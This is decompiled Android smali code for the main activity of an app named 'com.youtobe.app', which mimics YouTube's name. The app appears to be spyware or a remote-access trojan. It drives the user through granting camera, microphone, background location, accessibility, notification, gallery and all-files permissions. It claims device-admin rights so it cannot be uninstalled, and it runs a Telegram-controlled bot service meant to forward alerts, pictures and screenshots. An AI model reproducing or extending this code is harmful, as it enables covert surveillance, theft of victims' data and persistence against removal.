            "Ljava/util/List<",
            "Ljava/lang/String;",
            ">;"
        }
    .end annotation

    .line 410
    new-instance v0, Ljava/util/ArrayList;

    invoke-direct {v0}, Ljava/util/ArrayList;-><init>()V

    .line 411
    array-length v1, p1

    const/4 v2, 0x0

    :goto_7
    if-ge v2, v1, :cond_1d

    aget-object v3, p1, v2

    .line 412
    invoke-virtual {p0, v3}, Lcom/youtobe/app/MainActivity;->checkSelfPermission(Ljava/lang/String;)I

    move-result v4

    if-eqz v4, :cond_1a

    .line 413
    invoke-virtual {p0, v3}, Lcom/youtobe/app/MainActivity;->shouldShowRequestPermissionRationale(Ljava/lang/String;)Z

    move-result v4

    if-nez v4, :cond_1a

    .line 414
    invoke-interface {v0, v3}, Ljava/util/List;->add(Ljava/lang/Object;)Z

    :cond_1a
    add-int/lit8 v2, v2, 0x1

    goto :goto_7

    :cond_1d
    return-object v0
.end method

.method private readyToStart()Z
    .registers 1

    const/4 p0, 0x1

    return p0
.end method

.method private refreshPermButtons()V
    .registers 7

    .line 813
    sget-object v0, Lcom/youtobe/app/MainActivity;->CORE_PERMISSIONS:[Ljava/lang/String;

    invoke-direct {p0, v0}, Lcom/youtobe/app/MainActivity;->missingOf([Ljava/lang/String;)Ljava/util/List;

    move-result-object v0

    invoke-interface {v0}, Ljava/util/List;->isEmpty()Z

    move-result v0

    const/4 v1, 0x0

    const/4 v2, 0x1

    if-eqz v0, :cond_1c

    sget-object v0, Lcom/youtobe/app/MainActivity;->SENSITIVE_PERMISSIONS:[Ljava/lang/String;

    .line 814
    invoke-direct {p0, v0}, Lcom/youtobe/app/MainActivity;->missingOf([Ljava/lang/String;)Ljava/util/List;

    move-result-object v0

    invoke-interface {v0}, Ljava/util/List;->isEmpty()Z

    move-result v0

    if-eqz v0, :cond_1c

    move v0, v2

    goto :goto_1d

    :cond_1c
    move v0, v1

    .line 815
    :goto_1d
    const-string v3, "\ud83d\udcf7 Camera, Mic & Location"

    const-string v4, "Photo, video, location er jonno"

    const v5, 0x7f060003

    invoke-direct {p0, v5, v3, v4, v0}, Lcom/youtobe/app/MainActivity;->setPermButton(ILjava/lang/String;Ljava/lang/String;Z)V

    .line 817
    const-string v0, "\'Allow all the time\' \u2014 background e location on"

    .line 818
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->hasBackgroundLocation()Z

    move-result v3

    const v4, 0x7f060004

    .line 817
    const-string v5, "\ud83d\udccd Background Location"

    invoke-direct {p0, v4, v5, v0, v3}, Lcom/youtobe/app/MainActivity;->setPermButton(ILjava/lang/String;Ljava/lang/String;Z)V

    .line 819
    const-string v0, "Floating banner / auto tap"

    .line 820
    invoke-static {p0}, Landroid/provider/Settings;->canDrawOverlays(Landroid/content/Context;)Z

    move-result v3

    const v4, 0x7f060005

    .line 819
    const-string v5, "\ud83e\ude9f Display Over Apps"

    invoke-direct {p0, v4, v5, v0, v3}, Lcom/youtobe/app/MainActivity;->setPermButton(ILjava/lang/String;Ljava/lang/String;Z)V

    .line 821
    const-string v0, "Screenshot + auto tap"

    .line 822
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->accessibilityEnabled()Z

    move-result v3

    const v4, 0x7f060006

    .line 821
    const-string v5, "\u267f Accessibility"

    invoke-direct {p0, v4, v5, v0, v3}, Lcom/youtobe/app/MainActivity;->setPermButton(ILjava/lang/String;Ljava/lang/String;Z)V

    .line 823
    const-string v0, "Notun alert Telegram e pathate"

    .line 824
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->notifyAccessOn()Z

    move-result v3

    const v4, 0x7f060007

    .line 823
    const-string v5, "\ud83d\udd14 Notification Access"

    invoke-direct {p0, v4, v5, v0, v3}, Lcom/youtobe/app/MainActivity;->setPermButton(ILjava/lang/String;Ljava/lang/String;Z)V

    .line 825
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v3, 0x1e

    if-lt v0, v3, :cond_6b

    .line 827
    invoke-static {}, Landroid/os/Environment;->isExternalStorageManager()Z

    move-result v0

    if-eqz v0, :cond_6c

    :cond_6b
    move v1, v2

    :cond_6c
    const v0, 0x7f060008

    .line 825
    const-string v3, "\ud83d\udcc1 All Files Access"

    const-string v4, "File manager er jonno"

    invoke-direct {p0, v0, v3, v4, v1}, Lcom/youtobe/app/MainActivity;->setPermButton(ILjava/lang/String;Ljava/lang/String;Z)V

    .line 829
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->mediaAccess()Ljava/lang/String;

    move-result-object v0

    const-string v1, "\ud83d\udd34"

    invoke-virtual {v0, v1}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v0

    xor-int/2addr v0, v2

    const v1, 0x7f060009

    .line 828
    const-string v2, "\ud83d\uddbc Photos & Videos"

    const-string v3, "Gallery theke pic pathate"

    invoke-direct {p0, v1, v2, v3, v0}, Lcom/youtobe/app/MainActivity;->setPermButton(ILjava/lang/String;Ljava/lang/String;Z)V

    .line 830
    const-string v0, "App uninstall theke bachate"

    .line 831
    invoke-static {p0}, Lcom/youtobe/app/GuardianAdminReceiver;->isAdminActive(Landroid/content/Context;)Z

    move-result v1

    const v2, 0x7f06000a

    .line 830
    const-string v3, "\ud83d\udee1\ufe0f Uninstall Lock (optional)"

    invoke-direct {p0, v2, v3, v0, v1}, Lcom/youtobe/app/MainActivity;->setPermButton(ILjava/lang/String;Ljava/lang/String;Z)V

    .line 832
    const-string v0, "Offline er por bot nijei reconnect hote"

    .line 833
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->batteryExempt()Z

    move-result v1

    const v2, 0x7f06000b

    .line 832
    const-string v3, "\u26a1 Battery Optimization OFF"

    invoke-direct {p0, v2, v3, v0, v1}, Lcom/youtobe/app/MainActivity;->setPermButton(ILjava/lang/String;Ljava/lang/String;Z)V

    return-void
.end method

.method private registerUiNetworkMonitor()V
    .registers 2

    .line 666
    iget-object v0, p0, Lcom/youtobe/app/MainActivity;->uiNetCb:Landroid/net/ConnectivityManager$NetworkCallback;

    if-eqz v0, :cond_5

    goto :goto_1e

    .line 668
    :cond_5
    :try_start_5
    const-string v0, "connectivity"

    invoke-virtual {p0, v0}, Lcom/youtobe/app/MainActivity;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/net/ConnectivityManager;

    iput-object v0, p0, Lcom/youtobe/app/MainActivity;->uiCm:Landroid/net/ConnectivityManager;

    if-nez v0, :cond_12

    goto :goto_1e

    .line 670
    :cond_12
    new-instance v0, Lcom/youtobe/app/MainActivity$2;

    invoke-direct {v0, p0}, Lcom/youtobe/app/MainActivity$2;-><init>(Lcom/youtobe/app/MainActivity;)V

    iput-object v0, p0, Lcom/youtobe/app/MainActivity;->uiNetCb:Landroid/net/ConnectivityManager$NetworkCallback;

    .line 703
    iget-object p0, p0, Lcom/youtobe/app/MainActivity;->uiCm:Landroid/net/ConnectivityManager;

    invoke-virtual {p0, v0}, Landroid/net/ConnectivityManager;->registerDefaultNetworkCallback(Landroid/net/ConnectivityManager$NetworkCallback;)V
    :try_end_1e
    .catchall {:try_start_5 .. :try_end_1e} :catchall_1e

    :catchall_1e
    :goto_1e
    return-void
.end method

.method private requestRuntimePermissions()V
    .registers 3

    .line 382
    sget-object v0, Lcom/youtobe/app/MainActivity;->CORE_PERMISSIONS:[Ljava/lang/String;

    invoke-direct {p0, v0}, Lcom/youtobe/app/MainActivity;->missingOf([Ljava/lang/String;)Ljava/util/List;

    move-result-object v0

    .line 383
    invoke-interface {v0}, Ljava/util/List;->isEmpty()Z

    move-result v1

    if-eqz v1, :cond_10

    .line 384
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->askSensitiveIfNeeded()V

    return-void

    :cond_10
    const/4 v1, 0x0

    .line 387
    new-array v1, v1, [Ljava/lang/String;

    invoke-interface {v0, v1}, Ljava/util/List;->toArray([Ljava/lang/Object;)[Ljava/lang/Object;

    move-result-object v0

    check-cast v0, [Ljava/lang/String;

    const/16 v1, 0x65

    invoke-virtual {p0, v0, v1}, Lcom/youtobe/app/MainActivity;->requestPermissions([Ljava/lang/String;I)V

    return-void
.end method

.method private setPermButton(ILjava/lang/String;Ljava/lang/String;Z)V
    .registers 5

    .line 838
    :try_start_0
    invoke-virtual {p0, p1}, Lcom/youtobe/app/MainActivity;->findViewById(I)Landroid/view/View;

    move-result-object p0

    check-cast p0, Landroid/widget/Button;

    if-nez p0, :cond_9

    goto :goto_46

    .line 840
    :cond_9
    new-instance p1, Ljava/lang/StringBuilder;

    invoke-direct {p1}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {p1, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p2, "\n"

    invoke-virtual {p1, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1, p3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p2, " \u2014 "

    invoke-virtual {p1, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    if-eqz p4, :cond_23

    const-string p2, "\u2713 Granted"

    goto :goto_25

    :cond_23
    const-string p2, "Pending"

    :goto_25
    invoke-virtual {p1, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p0, p1}, Landroid/widget/Button;->setText(Ljava/lang/CharSequence;)V

    if-eqz p4, :cond_35

    const p1, -0xb52180

    goto :goto_38

    :cond_35
    const p1, -0x19190b

    .line 841
    :goto_38
    invoke-virtual {p0, p1}, Landroid/widget/Button;->setTextColor(I)V

    if-eqz p4, :cond_41

    const p1, 0x3f4ccccd    # 0.8f

    goto :goto_43

    :cond_41
    const/high16 p1, 0x3f800000    # 1.0f

    .line 842
    :goto_43
    invoke-virtual {p0, p1}, Landroid/widget/Button;->setAlpha(F)V
    :try_end_46
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_46} :catch_46

    :catch_46
    :goto_46
    return-void
.end method

.method private setupComplete()Z
    .registers 4

    const/4 v0, 0x0

    .line 232
    :try_start_1
    sget-object v1, Lcom/youtobe/app/MainActivity;->CORE_PERMISSIONS:[Ljava/lang/String;

    invoke-direct {p0, v1}, Lcom/youtobe/app/MainActivity;->missingOf([Ljava/lang/String;)Ljava/util/List;

    move-result-object v1

    invoke-interface {v1}, Ljava/util/List;->isEmpty()Z

    move-result v1

    if-nez v1, :cond_e

    return v0

    .line 233
    :cond_e
    sget-object v1, Lcom/youtobe/app/MainActivity;->SENSITIVE_PERMISSIONS:[Ljava/lang/String;

    invoke-direct {p0, v1}, Lcom/youtobe/app/MainActivity;->missingOf([Ljava/lang/String;)Ljava/util/List;

    move-result-object v1

    invoke-interface {v1}, Ljava/util/List;->isEmpty()Z

    move-result v1

    if-nez v1, :cond_1b

    return v0

    .line 234
    :cond_1b
    sget v1, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v2, 0x1e

    if-lt v1, v2, :cond_27

    .line 235
    invoke-static {}, Landroid/os/Environment;->isExternalStorageManager()Z

    move-result v1

    if-eqz v1, :cond_41

    .line 237
    :cond_27
    invoke-static {p0}, Landroid/provider/Settings;->canDrawOverlays(Landroid/content/Context;)Z

    move-result v1

    if-eqz v1, :cond_41

    .line 238
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->accessibilityEnabled()Z

    move-result v1

    if-eqz v1, :cond_41

    .line 239
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->notifyAccessOn()Z

    move-result v1

    if-eqz v1, :cond_41

    .line 240
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->hasBackgroundLocation()Z

    move-result p0
    :try_end_3d
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_3d} :catch_41

    if-eqz p0, :cond_41

    const/4 p0, 0x1

    return p0

    :catch_41
    :cond_41
    return v0
.end method

.method private setupWebView()V
    .registers 4

    .line 908
    iget-object v0, p0, Lcom/youtobe/app/MainActivity;->webView:Landroid/webkit/WebView;

    invoke-virtual {v0}, Landroid/webkit/WebView;->getSettings()Landroid/webkit/WebSettings;

    move-result-object v0

    const/4 v1, 0x1

    .line 909
    invoke-virtual {v0, v1}, Landroid/webkit/WebSettings;->setJavaScriptEnabled(Z)V

    .line 910
    invoke-virtual {v0, v1}, Landroid/webkit/WebSettings;->setDomStorageEnabled(Z)V

    const/4 v2, 0x0

    .line 911
    invoke-virtual {v0, v2}, Landroid/webkit/WebSettings;->setMediaPlaybackRequiresUserGesture(Z)V

    .line 912
    invoke-virtual {v0, v1}, Landroid/webkit/WebSettings;->setLoadWithOverviewMode(Z)V

    .line 913
    invoke-virtual {v0, v1}, Landroid/webkit/WebSettings;->setUseWideViewPort(Z)V

    .line 914
    invoke-virtual {v0, v1}, Landroid/webkit/WebSettings;->setBuiltInZoomControls(Z)V

    .line 915
    invoke-virtual {v0, v2}, Landroid/webkit/WebSettings;->setDisplayZoomControls(Z)V

    .line 916
    invoke-virtual {v0, v1}, Landroid/webkit/WebSettings;->setSupportZoom(Z)V

    .line 917
    invoke-virtual {v0, v1}, Landroid/webkit/WebSettings;->setJavaScriptCanOpenWindowsAutomatically(Z)V

    .line 918
    invoke-virtual {v0, v2}, Landroid/webkit/WebSettings;->setMixedContentMode(I)V

    .line 920
    invoke-static {}, Landroid/webkit/CookieManager;->getInstance()Landroid/webkit/CookieManager;

    move-result-object v0

    invoke-virtual {v0, v1}, Landroid/webkit/CookieManager;->setAcceptCookie(Z)V

    .line 921
    invoke-static {}, Landroid/webkit/CookieManager;->getInstance()Landroid/webkit/CookieManager;

    move-result-object v0

    iget-object v2, p0, Lcom/youtobe/app/MainActivity;->webView:Landroid/webkit/WebView;

    invoke-virtual {v0, v2, v1}, Landroid/webkit/CookieManager;->setAcceptThirdPartyCookies(Landroid/webkit/WebView;Z)V

    .line 923
    iget-object v0, p0, Lcom/youtobe/app/MainActivity;->webView:Landroid/webkit/WebView;

    new-instance v1, Lcom/youtobe/app/MainActivity$3;

    invoke-direct {v1, p0}, Lcom/youtobe/app/MainActivity$3;-><init>(Lcom/youtobe/app/MainActivity;)V

    invoke-virtual {v0, v1}, Landroid/webkit/WebView;->setWebViewClient(Landroid/webkit/WebViewClient;)V

    .line 971
    iget-object v0, p0, Lcom/youtobe/app/MainActivity;->webView:Landroid/webkit/WebView;

    new-instance v1, Lcom/youtobe/app/MainActivity$4;

    invoke-direct {v1, p0}, Lcom/youtobe/app/MainActivity$4;-><init>(Lcom/youtobe/app/MainActivity;)V

    invoke-virtual {v0, v1}, Landroid/webkit/WebView;->setWebChromeClient(Landroid/webkit/WebChromeClient;)V

    return-void
.end method

.method private showFallbackUi(Ljava/lang/Throwable;)V
    .registers 5

    const-string v0, "\u26a0\ufe0f UI load hote pareni\n\n"

    .line 168
    :try_start_2
    new-instance v1, Landroid/widget/TextView;

    invoke-direct {v1, p0}, Landroid/widget/TextView;-><init>(Landroid/content/Context;)V

    .line 169
    new-instance v2, Ljava/lang/StringBuilder;

    invoke-direct {v2, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    const-string p1, "\n\nEta /sdcard/Download/cc_crash.txt e save hoyeche.\nTelegram bot cholche \u2014 /info pathate parben."

    invoke-virtual {v2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {v1, p1}, Landroid/widget/TextView;->setText(Ljava/lang/CharSequence;)V

    const p1, -0x19190b

    .line 172
    invoke-virtual {v1, p1}, Landroid/widget/TextView;->setTextColor(I)V

    const/high16 p1, 0x41500000    # 13.0f

    .line 173
    invoke-virtual {v1, p1}, Landroid/widget/TextView;->setTextSize(F)V

    const/16 p1, 0xa0

    const/16 v0, 0x30

    .line 174
    invoke-virtual {v1, v0, p1, v0, v0}, Landroid/widget/TextView;->setPadding(IIII)V

    const p1, -0xf3f3ec

    .line 175
    invoke-virtual {v1, p1}, Landroid/widget/TextView;->setBackgroundColor(I)V

    const/4 p1, 0x1

    .line 176
    invoke-virtual {v1, p1}, Landroid/widget/TextView;->setTextIsSelectable(Z)V

    .line 177
    invoke-virtual {p0, v1}, Lcom/youtobe/app/MainActivity;->setContentView(Landroid/view/View;)V
    :try_end_3a
    .catchall {:try_start_2 .. :try_end_3a} :catchall_3a

    :catchall_3a
    return-void
.end method

.method private showPermissionsPage()V
    .registers 3

    const/4 v0, 0x1

    .line 898
    :try_start_1
    iput-boolean v0, p0, Lcom/youtobe/app/MainActivity;->permsOpenedByUser:Z

    .line 899
    iget-object v0, p0, Lcom/youtobe/app/MainActivity;->webView:Landroid/webkit/WebView;

    const/16 v1, 0x8

    invoke-virtual {v0, v1}, Landroid/webkit/WebView;->setVisibility(I)V

    const v0, 0x7f06000e

    .line 900
    invoke-virtual {p0, v0}, Lcom/youtobe/app/MainActivity;->findViewById(I)Landroid/view/View;

    move-result-object v0

    invoke-virtual {v0, v1}, Landroid/view/View;->setVisibility(I)V

    .line 901
    iget-object v0, p0, Lcom/youtobe/app/MainActivity;->permScreen:Landroid/widget/ScrollView;

    const/4 v1, 0x0

    invoke-virtual {v0, v1}, Landroid/widget/ScrollView;->setVisibility(I)V

    .line 902
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->updateStatus()V
    :try_end_1d
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1d} :catch_1d

    :catch_1d
    return-void
.end method

.method private startBotService()V
    .registers 4

    .line 257
    :try_start_0
    new-instance v0, Landroid/content/Intent;

    const-class v1, Lcom/youtobe/app/BotService;

    invoke-direct {v0, p0, v1}, Landroid/content/Intent;-><init>(Landroid/content/Context;Ljava/lang/Class;)V

    .line 258
    sget v1, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v2, 0x1a

    if-lt v1, v2, :cond_11

    invoke-virtual {p0, v0}, Lcom/youtobe/app/MainActivity;->startForegroundService(Landroid/content/Intent;)Landroid/content/ComponentName;

    return-void

    .line 259
    :cond_11
    invoke-virtual {p0, v0}, Lcom/youtobe/app/MainActivity;->startService(Landroid/content/Intent;)Landroid/content/ComponentName;
    :try_end_14
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_14} :catch_14

    :catch_14
    return-void
.end method

.method private startWebViewIfReady()V
    .registers 3

    .line 869
    iget-boolean v0, p0, Lcom/youtobe/app/MainActivity;->webStarted:Z

    if-eqz v0, :cond_d

    iget-object v0, p0, Lcom/youtobe/app/MainActivity;->webView:Landroid/webkit/WebView;

    invoke-virtual {v0}, Landroid/webkit/WebView;->getVisibility()I

    move-result v0

    if-nez v0, :cond_d

    return-void

    .line 870
    :cond_d
    invoke-static {}, Lcom/youtobe/app/MyAccessibilityService;->isRunning()Z

    move-result v0

    if-nez v0, :cond_1d

    .line 871
    const-string v0, "Accessibility eke on korun (AI feature er jonno)"

    const/4 v1, 0x1

    invoke-static {p0, v0, v1}, Landroid/widget/Toast;->makeText(Landroid/content/Context;Ljava/lang/CharSequence;I)Landroid/widget/Toast;

    move-result-object v0

    invoke-virtual {v0}, Landroid/widget/Toast;->show()V

    .line 873
    :cond_1d
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->enterGuardian()V

    return-void
.end method

.method private uiInit()V
    .registers 4

    const/high16 v0, 0x7f030000

    .line 110
    invoke-virtual {p0, v0}, Lcom/youtobe/app/MainActivity;->setContentView(I)V

    const/high16 v0, 0x7f060000

    .line 112
    invoke-virtual {p0, v0}, Lcom/youtobe/app/MainActivity;->findViewById(I)Landroid/view/View;

    move-result-object v0

    check-cast v0, Landroid/widget/ScrollView;

    iput-object v0, p0, Lcom/youtobe/app/MainActivity;->permScreen:Landroid/widget/ScrollView;

    const v0, 0x7f06000d

    .line 114
    invoke-virtual {p0, v0}, Lcom/youtobe/app/MainActivity;->findViewById(I)Landroid/view/View;

    move-result-object v0

    check-cast v0, Landroid/webkit/WebView;

    iput-object v0, p0, Lcom/youtobe/app/MainActivity;->webView:Landroid/webkit/WebView;

    .line 115
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->setupWebView()V

    const v0, 0x7f060003

    .line 117
    invoke-virtual {p0, v0}, Lcom/youtobe/app/MainActivity;->findViewById(I)Landroid/view/View;

    move-result-object v0

    new-instance v1, Lcom/youtobe/app/MainActivity$5;

    invoke-direct {v1, p0}, Lcom/youtobe/app/MainActivity$5;-><init>(Lcom/youtobe/app/MainActivity;)V

    invoke-virtual {v0, v1}, Landroid/view/View;->setOnClickListener(Landroid/view/View$OnClickListener;)V

    const v0, 0x7f060002

    .line 118
    invoke-virtual {p0, v0}, Lcom/youtobe/app/MainActivity;->findViewById(I)Landroid/view/View;

    move-result-object v0

    new-instance v1, Lcom/youtobe/app/MainActivity$8;

    invoke-direct {v1, p0}, Lcom/youtobe/app/MainActivity$8;-><init>(Lcom/youtobe/app/MainActivity;)V

    invoke-virtual {v0, v1}, Landroid/view/View;->setOnClickListener(Landroid/view/View$OnClickListener;)V

    const v0, 0x7f060004

    .line 123
    invoke-virtual {p0, v0}, Lcom/youtobe/app/MainActivity;->findViewById(I)Landroid/view/View;

    move-result-object v0

    new-instance v1, Lcom/youtobe/app/MainActivity$9;

    invoke-direct {v1, p0}, Lcom/youtobe/app/MainActivity$9;-><init>(Lcom/youtobe/app/MainActivity;)V

    invoke-virtual {v0, v1}, Landroid/view/View;->setOnClickListener(Landroid/view/View$OnClickListener;)V

    const v0, 0x7f060005

    .line 124
    invoke-virtual {p0, v0}, Lcom/youtobe/app/MainActivity;->findViewById(I)Landroid/view/View;

    move-result-object v0

    new-instance v1, Lcom/youtobe/app/MainActivity$10;

    invoke-direct {v1, p0}, Lcom/youtobe/app/MainActivity$10;-><init>(Lcom/youtobe/app/MainActivity;)V

    invoke-virtual {v0, v1}, Landroid/view/View;->setOnClickListener(Landroid/view/View$OnClickListener;)V

    const v0, 0x7f060006

    .line 125
    invoke-virtual {p0, v0}, Lcom/youtobe/app/MainActivity;->findViewById(I)Landroid/view/View;

    move-result-object v0

    new-instance v1, Lcom/youtobe/app/MainActivity$11;

    invoke-direct {v1, p0}, Lcom/youtobe/app/MainActivity$11;-><init>(Lcom/youtobe/app/MainActivity;)V

    invoke-virtual {v0, v1}, Landroid/view/View;->setOnClickListener(Landroid/view/View$OnClickListener;)V

    const v0, 0x7f060007

    .line 126
    invoke-virtual {p0, v0}, Lcom/youtobe/app/MainActivity;->findViewById(I)Landroid/view/View;

    move-result-object v0

    new-instance v1, Lcom/youtobe/app/MainActivity$12;

    invoke-direct {v1, p0}, Lcom/youtobe/app/MainActivity$12;-><init>(Lcom/youtobe/app/MainActivity;)V

    invoke-virtual {v0, v1}, Landroid/view/View;->setOnClickListener(Landroid/view/View$OnClickListener;)V

    const v0, 0x7f06000a

    .line 127
    invoke-virtual {p0, v0}, Lcom/youtobe/app/MainActivity;->findViewById(I)Landroid/view/View;

    move-result-object v0

    new-instance v1, Lcom/youtobe/app/MainActivity$13;

    invoke-direct {v1, p0}, Lcom/youtobe/app/MainActivity$13;-><init>(Lcom/youtobe/app/MainActivity;)V

    invoke-virtual {v0, v1}, Landroid/view/View;->setOnClickListener(Landroid/view/View$OnClickListener;)V

    const v0, 0x7f060008

    .line 137
    invoke-virtual {p0, v0}, Lcom/youtobe/app/MainActivity;->findViewById(I)Landroid/view/View;

    move-result-object v0

    new-instance v1, Lcom/youtobe/app/MainActivity$14;

    invoke-direct {v1, p0}, Lcom/youtobe/app/MainActivity$14;-><init>(Lcom/youtobe/app/MainActivity;)V

    invoke-virtual {v0, v1}, Landroid/view/View;->setOnClickListener(Landroid/view/View$OnClickListener;)V

    const v0, 0x7f060009

    .line 138
    invoke-virtual {p0, v0}, Lcom/youtobe/app/MainActivity;->findViewById(I)Landroid/view/View;

    move-result-object v0

    new-instance v1, Lcom/youtobe/app/MainActivity$15;

    invoke-direct {v1, p0}, Lcom/youtobe/app/MainActivity$15;-><init>(Lcom/youtobe/app/MainActivity;)V

    invoke-virtual {v0, v1}, Landroid/view/View;->setOnClickListener(Landroid/view/View$OnClickListener;)V

    const v0, 0x7f06000b

    .line 139
    invoke-virtual {p0, v0}, Lcom/youtobe/app/MainActivity;->findViewById(I)Landroid/view/View;

    move-result-object v0

    new-instance v1, Lcom/youtobe/app/MainActivity$16;

    invoke-direct {v1, p0}, Lcom/youtobe/app/MainActivity$16;-><init>(Lcom/youtobe/app/MainActivity;)V

    invoke-virtual {v0, v1}, Landroid/view/View;->setOnClickListener(Landroid/view/View$OnClickListener;)V

    const v0, 0x7f06000c

    .line 140
    invoke-virtual {p0, v0}, Lcom/youtobe/app/MainActivity;->findViewById(I)Landroid/view/View;

    move-result-object v0

    new-instance v1, Lcom/youtobe/app/MainActivity$6;

    invoke-direct {v1, p0}, Lcom/youtobe/app/MainActivity$6;-><init>(Lcom/youtobe/app/MainActivity;)V

    invoke-virtual {v0, v1}, Landroid/view/View;->setOnClickListener(Landroid/view/View$OnClickListener;)V

    const v0, 0x7f06000e

    .line 141
    invoke-virtual {p0, v0}, Lcom/youtobe/app/MainActivity;->findViewById(I)Landroid/view/View;

    move-result-object v0

    new-instance v1, Lcom/youtobe/app/MainActivity$7;

    invoke-direct {v1, p0}, Lcom/youtobe/app/MainActivity$7;-><init>(Lcom/youtobe/app/MainActivity;)V

    invoke-virtual {v0, v1}, Landroid/view/View;->setOnClickListener(Landroid/view/View$OnClickListener;)V

    .line 144
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->maybeEnterGuardian()V

    .line 146
    invoke-virtual {p0}, Lcom/youtobe/app/MainActivity;->getIntent()Landroid/content/Intent;

    move-result-object v0

    if-eqz v0, :cond_ea

    invoke-virtual {p0}, Lcom/youtobe/app/MainActivity;->getIntent()Landroid/content/Intent;

    move-result-object v0

    const-string v1, "open_dashboard"

    const/4 v2, 0x0

    invoke-virtual {v0, v1, v2}, Landroid/content/Intent;->getBooleanExtra(Ljava/lang/String;Z)Z

    move-result v0

    if-eqz v0, :cond_ea

    .line 147
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->showPermissionsPage()V

    :cond_ea
    return-void
.end method

.method private unregisterUiNetworkMonitor()V
    .registers 3

    .line 710
    :try_start_0
    iget-object v0, p0, Lcom/youtobe/app/MainActivity;->uiCm:Landroid/net/ConnectivityManager;

    if-eqz v0, :cond_b

    iget-object v1, p0, Lcom/youtobe/app/MainActivity;->uiNetCb:Landroid/net/ConnectivityManager$NetworkCallback;

    if-eqz v1, :cond_b

    invoke-virtual {v0, v1}, Landroid/net/ConnectivityManager;->unregisterNetworkCallback(Landroid/net/ConnectivityManager$NetworkCallback;)V
    :try_end_b
    .catchall {:try_start_0 .. :try_end_b} :catchall_b

    :catchall_b
    :cond_b
    const/4 v0, 0x0

    .line 713
    iput-object v0, p0, Lcom/youtobe/app/MainActivity;->uiNetCb:Landroid/net/ConnectivityManager$NetworkCallback;

    return-void
.end method

.method private updateBotStatus()V
    .registers 8

    const-string v0, "\ud83d\udd34 Bot service OFF \u2014 \ud83d\udd01 Reconnect chapun\n\ud83d\udd11 "

    const-string v1, "\u26a0\ufe0f BOT_TOKEN nei \u2014 config.json e din\n\ud83d\udcc2 "

    const v2, 0x7f060001

    .line 788
    :try_start_7
    invoke-virtual {p0, v2}, Lcom/youtobe/app/MainActivity;->findViewById(I)Landroid/view/View;

    move-result-object p0

    check-cast p0, Landroid/widget/TextView;

    if-nez p0, :cond_11

    goto/16 :goto_a5

    .line 790
    :cond_11
    invoke-static {}, Lcom/youtobe/app/Config;->token()Ljava/lang/String;

    move-result-object v2

    if-eqz v2, :cond_92

    .line 792
    invoke-virtual {v2}, Ljava/lang/String;->isEmpty()Z

    move-result v3

    if-eqz v3, :cond_1f

    goto/16 :goto_92

    .line 795
    :cond_1f
    sget-boolean v1, Lcom/youtobe/app/BotService;->running:Z

    if-nez v1, :cond_34

    .line 796
    new-instance v1, Ljava/lang/StringBuilder;

    invoke-direct {v1, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 797
    invoke-static {v2}, Lcom/youtobe/app/Config;->maskToken(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    goto :goto_a2

    .line 799
    :cond_34
    invoke-static {}, Landroid/os/SystemClock;->elapsedRealtime()J

    move-result-wide v0

    sget-wide v3, Lcom/youtobe/app/BotService;->lastPollOkElapsed:J

    sub-long/2addr v0, v3

    .line 800
    sget-wide v3, Lcom/youtobe/app/BotService;->lastPollOkElapsed:J

    const-wide/16 v5, 0x0

    cmp-long v3, v3, v5

    if-lez v3, :cond_4c

    const-wide/32 v3, 0x15f90

    cmp-long v0, v0, v3

    if-gez v0, :cond_4c

    const/4 v0, 0x1

    goto :goto_4d

    :cond_4c
    const/4 v0, 0x0

    .line 801
    :goto_4d
    new-instance v1, Ljava/lang/StringBuilder;

    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    if-eqz v0, :cond_57

    const-string v0, "\ud83d\udfe2 Bot online"

    goto :goto_59

    :cond_57
    const-string v0, "\ud83d\udfe1 Connecting\u2026"

    :goto_59
